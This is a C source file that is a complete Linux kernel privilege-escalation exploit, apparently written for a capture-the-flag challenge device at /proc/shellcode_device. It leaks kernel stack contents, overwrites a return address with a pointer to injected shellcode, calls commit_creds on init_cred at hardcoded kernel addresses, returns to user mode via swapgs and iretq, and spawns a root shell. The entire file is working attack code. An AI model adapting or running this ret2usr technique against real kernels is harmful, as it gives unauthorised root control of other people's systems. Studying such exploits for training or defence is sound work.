#define _GNU_SOURCE
#include <assert.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <signal.h>
#include <unistd.h>
#include <stdint.h>
#include <pthread.h>
#include <syscall.h>
#include <sys/msg.h>
#include <sys/shm.h>
#include <sys/types.h>
#include <sys/xattr.h>
#include <linux/capability.h>
#include <linux/types.h>

typedef uint8_t u8;
typedef uint16_t u16;
typedef uint32_t u32;
typedef uint64_t u64;

typedef int8_t i8;
typedef int16_t i16;
typedef int32_t i32;
typedef int64_t i64;

#define DEBUG
#ifdef DEBUG
#define errExit(msg)        \
    do                      \
    {                       \
        perror(msg);        \
        exit(EXIT_FAILURE); \
    } while (0)
#define WAIT()                \
    do                        \
    {                         \
        puts("[WAITING...]"); \
        getchar();            \
    } while (0)

#define logOK(msg, ...) dprintf(2, "[+] " msg "\n", ##__VA_ARGS__);
#define logInfo(msg, ...) dprintf(2, "[*] " msg "\n", ##__VA_ARGS__);
#define logErr(msg, ...) dprintf(2, "[!] " msg "\n", ##__VA_ARGS__);
#else
#define errExit(...) \
    do               \
    {                \
    } while (0)

#define WAIT(...) errExit(...)
#define logOK(...) errExit(...)
#define logInfo(...) errExit(...)
#define logErr(...) errExit(...)
#endif

#define dev "/proc/shellcode_device"

u64 user_ip;
u64 user_cs;
u64 user_rflags;
u64 user_sp;
u64 user_ss;

void get_shell()
{
    if (getuid())
    {
        errExit("NO ROOT");
    }
    logOK("Rooted!");
    char *argv[] = {"/bin/sh", NULL};
    char *envp[] = {NULL};
    execve(argv[0], argv, envp);
}

void save_state()
{
    __asm__(
        ".intel_syntax noprefix;"
        "mov user_cs, cs;"
        "mov user_ss, ss;"
        "mov user_sp, rsp;"
        "pushf;"
        "pop user_rflags;"
        ".att_syntax;"
        );
    user_ip = (u64)get_shell + 5;
    logInfo("Saved user state");
}

void pin_cpu(int cpu_num)
{
    cpu_set_t cpu_set;
    CPU_ZERO(&cpu_set);
    CPU_SET(cpu_num, &cpu_set);
    if (sched_setaffinity(syscall(SYS_gettid), sizeof(cpu_set_t), &cpu_set) != 0)
        errExit("sched_setaffinity failed");
    logOK("Process pinned to CPU %d", cpu_num);
    return;
}

i64 global_fd;
u64 cookie;
u64 *shellcode_addr = 0xffffc90000025000;
u64 init_cred = 0xffffffff82443f20;
u64 prepare_kernel_cred = 0xffffffff810881d0;
u64 commit_creds = 0xffffffff81087e90;

void shellcode()
{
    __asm__(
        ".intel_syntax noprefix;"
        "mov rdi, 0xffffffff82443f20;"
        "mov rbx, 0xffffffff81087e90;"
        "call rbx;"
        "add rsp, 0x120;"
        "swapgs;"
        "iretq;"
        ".att_syntax;"
        );
}

void _read(i64 * buf, size_t size)
{
    read(global_fd, buf, size);
}

void _write(i64 * buf, size_t size)
{
    write(global_fd, buf, size);
}

void exploit()
{
    i64 * buf = calloc(0x100, sizeof(i64));
    if (!buf)
        errExit("Failed to allocate memory for buffer");
    printf("buf = %p\n", buf);
    _read(buf, 10 * sizeof(i64));
    for(int i = 0; i < 30; i++)
    {
        printf("buf[%d] = %lx\n", i, buf[i]);
    }
    save_state();
    memcpy(&buf[20], &shellcode + 8, 0x50);
    buf[7] = &shellcode_addr[20];
    for(int i = 5; i < 10; i++)
        buf[i] = buf[i + 1];
    printf("userss: %lx\n", user_ss);
    printf("usersp: %lx\n", user_sp);
    printf("userip: %lx\n", user_ip);
    printf("usercs: %lx\n", user_cs);
    printf("userrflags: %lx\n", user_rflags);
    _write(buf, 40 * sizeof(i64));
    get_shell();
}

int main(int argc, char **argv, char **envp)
{
    signal(SIGSEGV, get_shell);
    global_fd = open(dev, O_RDWR);
    if (global_fd < 0)
        errExit("Failed to open device");
    logOK("Opened device %s with fd %ld", dev, global_fd);
    exploit();
}
